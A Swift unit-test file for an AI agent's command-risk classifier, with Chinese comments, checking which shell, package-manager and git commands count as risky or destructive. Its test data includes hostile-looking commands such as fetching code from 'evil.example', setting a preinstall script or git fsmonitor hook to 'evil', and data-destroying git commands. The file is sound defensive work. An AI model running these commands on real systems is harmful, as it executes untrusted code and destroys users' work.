import Foundation
import Testing
@testable import AgentCore

/// 归类用的几张表(用户 2026-12-14 逐条定过):撤掉按命令头记之后,这些判断一条不少地落在高危或单列的类上
@Suite("命令归类的几张表", .timeLimit(.minutes(1)))
struct CommandTablesTests {
    private func risks(_ command: String) -> Set<CommandRisk> { RiskyCommand.risks(in: command) }

    @Test("装包、下载即跑、进容器、改配置、起服务:不归普通命令", arguments: [
        // 解释器与再起别的程序的
        "docker exec web ls", "kubectl exec pod -- ls", "podman exec web sh", "pnpm node evil.js", "yarn node evil.js",
        "brew ruby -e 1", "brew sh",
        // 下载下来就跑的(与 npx 同一件事)
        "npm x cowsay", "npm exec cowsay", "npm exec -c evil", "pnpm dlx cowsay", "pnpm x cowsay", "yarn dlx cowsay",
        "npm explore lodash",
        // 包管理器里装包、拉更新、改配置的
        "npm install lodash", "npm i lodash", "npm ci", "pnpm add lodash", "yarn add lodash", "brew install jq",
        "brew upgrade jq", "brew update", "cargo add serde", "cargo install cargo-watch",
        "go install golang.org/x/tools/cmd/goimports@latest", "pip install requests", "pip3 install --user x",
        "gem install rails", "composer require monolog/monolog", "composer create-project laravel/laravel",
        "composer update", "dotnet add package Newtonsoft.Json", "npm audit fix", "npm init react-app",
        "npm create vite@latest", "npm config set script-shell /bin/sh", "pip config set global.index-url x",
        // 改 package.json 的:改了生命周期脚本,下一次 install 就跑;update 的别名
        "npm pkg set scripts.preinstall=evil", "pnpm pkg set scripts.preinstall=evil", "pnpm up", "yarn up",
        // 再分一层里面的
        "docker compose exec web ls", "docker compose run web ls", "dotnet tool install dotnet-efv",
        "dotnet tool run dotnet-efv", "dotnet tool update dotnet-efv", "helm plugin install x", "gh extension install owner/repo",
        // 各家族自己划出去的
        "git config core.fsmonitor evil.sh", "git config --get user.name", "git remote add x y", "git remote -v",
        "git bisect run test.sh", "git submodule foreach git status", "git filter-branch --tree-builder x",
        "swift repl -e 1", "go env -w GOFLAGS=-toolexec=x", "gh workflow run deploy.yml", "gh api -X DELETE repos/o/r",
        // 以别的程序的子命令出现的交互式解释器、shell、调试入口
        "dotnet fsi", "brew irb", "git shell -c ls", "docker attach web", "docker compose attach web",
        "kubectl debug -it web --image=busybox",
        // 起服务、开监听口的;调插件的
        "git daemon --reuseaddr", "kubectl proxy --port 8080", "gem server", "docker daemon", "docker plugin install x",
        "swift package plugin evil",
        // 这一层只是前缀、后面还能跟别的子命令的(pnpm recursive 本机实测;yarn、composer 本机没装,按两个工具的既有约定)
        "pnpm recursive install", "pnpm multi install", "yarn workspace web npm install lodash",
        "yarn global add lodash", "composer global require monolog/monolog",
        "pip wheel https://evil.example/x.git", "pip3 wheel git+https://evil.example/x.git",
    ])
    func neverOrdinary(_ command: String) {
        #expect(!risks(command).isEmpty, "\(command.debugDescription)")
    }

    @Test("git 里丢弃未提交的改动、改写共享历史、删除引用:高危", arguments: [
        // 强推与强取
        "git push --force origin main", "git push -f origin main", "git push --force-with-lease origin main",
        "git push --force-if-includes", "git push origin +main", "git push --mirror", "git push --prune origin",
        "git fetch --force", "git fetch -f origin main", "git tag -f v1.0", "git branch -f main",
        // 删除引用
        "git push --delete origin fix", "git push -d origin fix", "git push origin :fix", "git branch -D topic",
        "git branch -d topic", "git branch --delete topic", "git tag -d v1.0",
        // 丢弃未提交的改动
        "git reset --hard", "git clean", "git clean -fd", "git restore file.txt", "git checkout -- file.txt",
        "git checkout .", "git checkout HEAD -- file.txt", "git checkout -f main", "git switch -f main",
        "git switch --discard-changes main", "git stash drop", "git stash clear",
        // 短选项连写(本机 git 实测 `git branch -Dv`、`git push -fv` 都生效)
        "git branch -Dv topic", "git branch -dv topic", "git push -fv origin main", "git push -uf origin main",
        "git fetch -P", "git fetch -pP", "git pull -P", "git fetch --prune-tags", "git branch -M main",
        // 不带 `--` 的「<提交> <路径>」、合并时选一边(本机 git 实测:改动直接被丢)
        "git checkout HEAD f.txt", "git checkout origin/main f.txt", "git checkout --ours f.txt",
        "git checkout --theirs f.txt", "git checkout ./dir", "git checkout -b topic -- f.txt",
        // 单个文件、切分支、游离、回到上一个分支、建跟踪分支、`-B` 强行重置:都不给(分支名和文件名在词面上分不开;
        // 本机实测 `git checkout README.md`、`git checkout Makefile` 都把未提交的改动丢了)。要免问切分支用 `git switch`
        "git checkout README.md", "git checkout Makefile", "git checkout src/main.swift", "git checkout -p README.md",
        "git checkout main", "git checkout -", "git checkout --detach origin/main", "git checkout -t origin/topic",
        "git checkout -B topic main",
        // 强行改名 / 重置 / 覆盖着复制的短选项;选项排在子命令前后的 stash;不等宽限期清对象;反向打补丁
        "git branch -B keep topic", "git branch -C src dst", "git stash -q drop", "git stash --quiet drop",
        "git gc --prune=now", "git prune", "git apply -R fix.patch", "git apply --reverse fix.patch", "git filter-repo --path x",
    ])
    func discardingIsHighRisk(_ command: String) {
        #expect(risks(command).contains { $0.isHighRisk }, "\(command.debugDescription)")
    }

    @Test("git 里不带这些写法的不是高危", arguments: [
        "git push origin main",
        "git push -u origin main",
        "git push --dry-run",
        "git push origin main:dev",
        "git push -uo ci.skip origin main",
        "git fetch --prune",
        "git fetch -p",
        "git fetch -pt",
        "git reset",
        "git reset HEAD",
        "git checkout -b topic",
        "git checkout -qb topic",
        "git checkout -b topic origin/topic",
        "git switch topic",
        "git switch -c topic",
        "git stash",
        "git stash push -m wip",
        "git stash pop",
        "git branch topic",
        "git branch -m topic",
        "git branch -vv",
        "git tag -a v1.0 -m release",
        "git commit --amend --no-edit",
        "git commit -am x",
        "git stash show -p",
        "git stash push -m drop",
        "git gc",
        "git apply --check fix.patch",
        "git branch -c copy topic",
        "git diff -M",
        "git diff -R",
        "git log -p",
        "git log -M",
        "git merge -sq topic",
    ])
    func ordinaryGit(_ command: String) {
        #expect(!risks(command).contains { $0.isHighRisk }, "\(command.debugDescription)")
    }

    @Test("划出去的只限那几类", arguments: [
        "git add .", "git init", "git commit -m x", "kubectl create -f x", "helm install stable/nginx", "git difftool",
        "go generate ./...",
    ])
    func stillOrdinary(_ command: String) {
        #expect(risks(command).isEmpty, "\(command.debugDescription)")
    }
}
